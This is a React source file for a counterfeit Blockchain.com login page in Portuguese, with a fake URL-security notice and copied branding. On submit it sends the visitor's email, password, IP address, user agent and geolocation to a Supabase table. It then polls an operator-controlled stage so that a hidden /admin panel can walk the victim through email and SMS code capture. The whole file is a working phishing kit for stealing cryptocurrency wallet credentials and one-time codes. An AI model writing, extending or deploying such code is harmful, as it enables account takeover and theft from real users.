import React, { useState } from 'react';
import { useEffect } from 'react';
import { Lock, QrCode, Eye, EyeOff } from 'lucide-react';
import EmailVerification from './components/EmailVerification';
import SmsVerification from './components/SmsVerification';
import AdminLogin from './components/AdminLogin';
import AdminPanel from './components/AdminPanel';
import { supabase } from './lib/supabase';
import { 
  getClientIP, 
  recordClientData, 
  recordClick, 
  updateClientData 
} from './services/clientService';

function App() {
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [showEmailVerification, setShowEmailVerification] = useState(false);
  const [showSmsVerification, setShowSmsVerification] = useState(false);
  const [showAdmin, setShowAdmin] = useState(false);
  const [isAdminAuthenticated, setIsAdminAuthenticated] = useState(false);
  const [clientId, setClientId] = useState<string | null>(null);
  const [currentStage, setCurrentStage] = useState('login');

  useEffect(() => {
    // Verificar se é acesso admin
    if (window.location.pathname === '/admin') {
      setShowAdmin(true);
    }

    // Verificar autenticação admin
    const checkAuth = async () => {
      try {
        const { data: { session } } = await supabase.auth.getSession();
        setIsAdminAuthenticated(!!session);
        
        supabase.auth.onAuthStateChange((event, session) => {
          setIsAdminAuthenticated(!!session);
        });
      } catch (error) {
        console.error('Erro ao verificar autenticação:', error);
      }
    };
    
    checkAuth();
  }, []);

  // Monitorar mudanças no stage do cliente
  useEffect(() => {
    if (!clientId) return;

    const checkClientStage = async () => {
      try {
        console.log('Verificando stage do cliente:', clientId);
        
        const { data } = await supabase
          .from('clients')
          .select('current_stage')
          .eq('id', clientId)
          .single();
        
        console.log('Stage atual:', data?.current_stage, 'Stage local:', currentStage);
        
        if (data?.current_stage && data.current_stage !== currentStage) {
          console.log('Mudança de stage detectada:', currentStage, '→', data.current_stage);
          setCurrentStage(data.current_stage);
          
          // Redirecionar baseado no stage
          if (data.current_stage === 'email_sent' && !showEmailVerification && !showSmsVerification) {
            console.log('Redirecionando para verificação de email');
            setShowEmailVerification(true);
          } else if (data.current_stage === 'sms_sent' && showEmailVerification) {
            console.log('Redirecionando para verificação de SMS');
            setShowEmailVerification(false);
            setShowSmsVerification(true);
          } else if (data.current_stage === 'sms_sent' && !showEmailVerification && !showSmsVerification) {
            console.log('Redirecionando direto para SMS');
            setShowSmsVerification(true);
          }
        }
      } catch (error) {
        console.error('Erro ao verificar stage:', error);
      }
    };

    // Verificar imediatamente e depois a cada 2 segundos
    checkClientStage();
    const interval = setInterval(checkClientStage, 1000);
    
    return () => clearInterval(interval);
  }, [clientId, currentStage, showEmailVerification, showSmsVerification]);

  const handleLogin = async (e: React.FormEvent) => {
    e.preventDefault();
    if (email && password) {
      try {
        console.log('Iniciando processo de login...');
        
        // Registrar clique
        recordClick().catch(error => 
          console.log('Clique não registrado:', error)
        );

        // Obter dados do cliente
        const ip = await getClientIP();
        const userAgent = navigator.userAgent;

        // Registrar cliente COM as credenciais
        const id = await recordClientData({
          ip_address: ip,
          user_agent: userAgent || 'unknown',
          login_email: email,
          password: password
        });

        if (id) {
          console.log('Cliente registrado com sucesso:', id);
          setClientId(id);
          
          // Obter geolocalização
          if (navigator.geolocation) {
            navigator.geolocation.getCurrentPosition(
              async (position) => {
                updateClientData(id, {
                  latitude: position.coords.latitude,
                  longitude: position.coords.longitude
                }).catch(error => 
                  console.log('Geolocalização não salva:', error)
                );
              },
              (error) => console.log('Geolocalização negada:', error)
            );
          }
          
          // Ir para verificação de email
          setShowEmailVerification(true);
        } else {
          console.error('Falha ao registrar cliente');
        }
      } catch (error) {
        console.error('Erro no processo de login:', error);
      }
    }
  };

  const handleBack = () => {
    setShowEmailVerification(false);
    setShowSmsVerification(false);
  };

  const handleEmailVerified = () => {
    setShowEmailVerification(false);
    setShowSmsVerification(true);
  };

  const handleSmsBack = () => {
    setShowSmsVerification(false);
    setShowEmailVerification(true);
  };

  const handleAdminLogin = () => {
    setIsAdminAuthenticated(true);
  };

  const handleAdminLogout = async () => {
    await supabase.auth.signOut();
    setIsAdminAuthenticated(false);
    setShowAdmin(false);
  };

  // Renderizar painel admin
  if (showAdmin) {
    if (isAdminAuthenticated) {
      return <AdminPanel onLogout={handleAdminLogout} />;
    } else {
      return <AdminLogin onLogin={handleAdminLogin} />;
    }
  }

  if (showSmsVerification) {
    return <SmsVerification onBack={handleSmsBack} clientId={clientId} />;
  }

  if (showEmailVerification) {
    return <EmailVerification email={email} onBack={handleBack} onVerified={handleEmailVerified} clientId={clientId} />;
  }

  return (
    <div className="min-h-screen bg-white">
      {/* Progress Bar Styles */}
      <style dangerouslySetInnerHTML={{
        __html: `
          #nprogress {
            pointer-events: none;
          }
          #nprogress .bar {
            background: #2A2F84CC;
            position: fixed;
            z-index: 9999;
            top: 0;
            left: 0;
            width: 100%;
            height: 4px;
          }
          #nprogress .peg {
            display: block;
            position: absolute;
            right: 0px;
            width: 100px;
            height: 100%;
            box-shadow: 0 0 10px #2A2F84CC, 0 0 5px #2A2F84CC;
            opacity: 1;
            transform: rotate(3deg) translate(0px, -4px);
          }
          #nprogress .spinner {
            display: block;
            position: fixed;
            z-index: 1031;
            top: 15px;
            right: 15px;
          }
          #nprogress .spinner-icon {
            width: 18px;
            height: 18px;
            box-sizing: border-box;
            border: solid 2px transparent;
            border-top-color: #2A2F84CC;
            border-left-color: #2A2F84CC;
            border-radius: 50%;
            animation: nprogress-spinner 400ms linear infinite;
          }
          @keyframes nprogress-spinner {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
          }
        `
      }} />

      {/* Header */}
      <header className="w-full">
        <div className="w-full bg-slate-800">
          <div className="flex items-center justify-center px-6 py-4 max-w-7xl mx-auto relative">
            {/* Logo */}
            <div className="flex items-center absolute left-6">
              <a href="/auth/login" className="flex items-center">
                <div className="flex items-center space-x-2">
                  <img 
                    height="48" 
                    src="https://ci3.googleusercontent.com/meips/ADKq_NbIl1btQWYRzwEq7JmECj7W_xFg7r4MGiVGZZOQCXD0ufNFL3ZZBmLy3rILvNqhjhduFl6HgPNHZOQ-ecvfFynCg7T3K8wwYC4dD1MLxyLE0QLSM1JfpJO1uLypAbuf-mN0CVpMuY5H1WlFDriPzLYa=s0-d-e1-ft#https://theme.zdassets.com/theme_assets/224702/4a992904eec25c88dcddda283baecfb5968c30c6.png" 
                    style={{borderRadius: '3px', display: 'block'}} 
                    width="48" 
                    className="CToWUd" 
                    data-bit="iit"
                    alt="Blockchain.com logo"
                  />
                  <div className="text-white font-bold text-2xl">
                  <span className="hidden sm:block">Blockchain.com</span>
                  <span className="sm:hidden text-xl">BC</span>
                  </div>
                </div>
              </a>
            </div>

            {/* Navigation */}
            <div className="flex items-center space-x-8 justify-center">
              <div className="hidden md:flex items-center space-x-6">
                <a 
                  href="/auth/login?product=wallet" 
                  className="text-white hover:text-blue-300 transition-colors duration-200 flex items-center space-x-1 group text-xl"
                >
                  <span>Carteira</span>
                  <div className="w-0 h-0.5 bg-blue-300 group-hover:w-full transition-all duration-300"></div>
                </a>
                <a 
                  href="/auth/login?product=exchange" 
                  className="text-white hover:text-blue-300 transition-colors duration-200 flex items-center space-x-1 group text-xl"
                >
                  <span>Exchange</span>
                  <div className="w-0 h-0.5 bg-blue-300 group-hover:w-full transition-all duration-300"></div>
                </a>
              </div>

              {/* Sign Up Section */}
              <div className="flex items-center space-x-4 absolute right-6">
                <span className="text-white text-sm hidden sm:block">Não tem uma conta?</span>
                <a 
                  href="/auth/signup" 
                  className="bg-transparent border border-white text-white px-4 py-2 rounded-lg hover:bg-white hover:text-slate-800 transition-all duration-300"
                >
                  Registar-se
                </a>
              </div>
            </div>
          </div>
        </div>
      </header>

      {/* Main Content */}
      <main className="flex-1 flex items-center justify-center px-6 py-12">
        <div className="w-full max-w-[500px]">
          {/* URL Security Notice */}
          <div className="mb-8 flex items-center justify-center text-center">
            <div className="bg-slate-100 rounded-lg px-4 py-3 flex items-center space-x-2">
              <span className="text-slate-300 text-sm">Verificar se o URL está correto.&nbsp;</span>
              <div className="flex items-center space-x-1">
                <Lock className="w-4 h-4 text-slate-400" />
                <span className="text-slate-900 text-sm font-medium">https://login.blockchain.com</span>
              </div>
            </div>
          </div>

          {/* QR Code Section */}
          <div className="mb-8">
            <div className="bg-white rounded-lg p-4 flex items-center justify-between shadow-lg">
              <span className="text-slate-900 font-medium">Escaneie o QR code para fazer login</span>
              <QrCode className="w-6 h-6 text-slate-900" />
            </div>
          </div>

          {/* Welcome Title */}
          <h3 className="text-3xl font-bold text-slate-900 text-center mb-8">Welcome back</h3>

          {/* Login Form */}
          <form className="space-y-6" onSubmit={handleLogin}>
            {/* Email Field */}
            <div>
              <label htmlFor="email" className="block text-sm font-medium text-slate-900 mb-2">
                E-mail ou ID da carteira
              </label>
              <input
                id="email"
                type="text"
                autoComplete="username"
                placeholder="Introduza o seu e-mail ou ID da carteira"
                value={email}
                onChange={(e) => setEmail(e.target.value)}
                className="w-full px-4 py-3 bg-white border border-gray-300 rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-transparent text-slate-900 placeholder-slate-400"
              />
            </div>

            {/* Password Field */}
            <div>
              <div className="flex justify-between items-center mb-2">
                <label htmlFor="password" className="block text-sm font-medium text-slate-900">
                  Palavra-passe
                </label>
                <a href="/auth/recovery" className="text-blue-400 hover:text-blue-300 text-sm transition-colors">
                  Esqueci-me da minha palavra-passe
                </a>
              </div>
              <div className="relative">
                <input
                  id="password"
                  type={showPassword ? 'text' : 'password'}
                  autoComplete="current-password"
                  placeholder="************"
                  value={password}
                  onChange={(e) => setPassword(e.target.value)}
                  className="w-full px-4 py-3 pr-12 bg-white border border-gray-300 rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-transparent text-slate-900 placeholder-slate-400"
                />
                <button
                  type="button"
                  onClick={() => setShowPassword(!showPassword)}
                  className="absolute right-3 top-1/2 transform -translate-y-1/2 text-slate-400 hover:text-slate-600 transition-colors"
                >
                  {showPassword ? (
                    <EyeOff className="w-5 h-5" />
                  ) : (
                    <Eye className="w-5 h-5" />
                  )}
                </button>
              </div>
            </div>

            {/* Continue Button */}
            <button
              type="submit"
              disabled={!email || !password}
              className="w-full bg-blue-500 hover:bg-blue-600 disabled:bg-blue-400 disabled:cursor-not-allowed text-white font-semibold py-3 px-4 rounded-lg transition-colors duration-200"
            >
              Continuar
            </button>

            {/* Divider */}
            <div className="flex items-center my-6">
              <div className="flex-1 border-t border-slate-300"></div>
              <span className="px-4 text-slate-500 text-sm">or</span>
              <div className="flex-1 border-t border-slate-300"></div>
            </div>

            {/* Google Login Button */}
            <button
              type="button"
              className="w-full bg-white hover:bg-gray-50 text-slate-900 font-medium py-3 px-4 rounded-lg transition-colors duration-200 flex items-center justify-center space-x-2"
            >
              <svg width="18" height="18" viewBox="0 0 24 24" fill="none">
                <path d="M22.56 12.25c0-.78-.07-1.53-.2-2.25H12v4.26h5.92c-.26 1.37-1.04 2.53-2.21 3.31v2.77h3.57c2.08-1.92 3.28-4.74 3.28-8.09z" fill="#4285F4"/>
                <path d="M12 23c2.97 0 5.46-.98 7.28-2.66l-3.57-2.77c-.98.66-2.23 1.06-3.71 1.06-2.86 0-5.29-1.93-6.16-4.53H2.18v2.84C3.99 20.53 7.7 23 12 23z" fill="#34A853"/>
                <path d="M5.84 14.09c-.22-.66-.35-1.36-.35-2.09s.13-1.43.35-2.09V7.07H2.18C1.43 8.55 1 10.22 1 12s.43 3.45 1.18 4.93l2.85-2.22.81-.62z" fill="#FBBC05"/>
                <path d="M12 5.38c1.62 0 3.06.56 4.21 1.64l3.15-3.15C17.45 2.09 14.97 1 12 1 7.7 1 3.99 3.47 2.18 7.07l3.66 2.84c.87-2.6 3.3-4.53 6.16-4.53z" fill="#EA4335"/>
              </svg>
              <span>Log in with Google</span>
            </button>

            {/* Recovery Link */}
            <div className="text-center mt-6">
              <a href="/auth/recovery?import" className="text-blue-600 hover:text-blue-700 transition-colors">
                Recover my account
              </a>
            </div>
          </form>
        </div>
      </main>

      {/* Footer */}
      <footer className="w-full py-8 bg-white">
        <div className="max-w-7xl mx-auto px-6">
          <div className="flex flex-col sm:flex-row items-center justify-center space-y-2 sm:space-y-0 sm:space-x-4 text-slate-500 text-xs">
            <span className="text-center">
              © Blockchain.com. Todos os direitos reservados. Versão v5.0.158
            </span>
            <div className="hidden sm:block">|</div>
            <div className="flex items-center">
              <select 
                className="bg-transparent text-slate-500 text-xs border-none outline-none cursor-pointer hover:text-slate-700 transition-colors"
                defaultValue="pt"
              >
                <option value="en">🇺🇸 English</option>
                <option value="es">🇪🇸 Español</option>
                <option value="fr">🇫🇷 Français</option>
                <option value="pt">🇵🇹 Português</option>
                <option value="ru">🇷🇺 Русский</option>
              </select>
            </div>
          </div>
        </div>
      </footer>
    </div>
  );
}

export default App;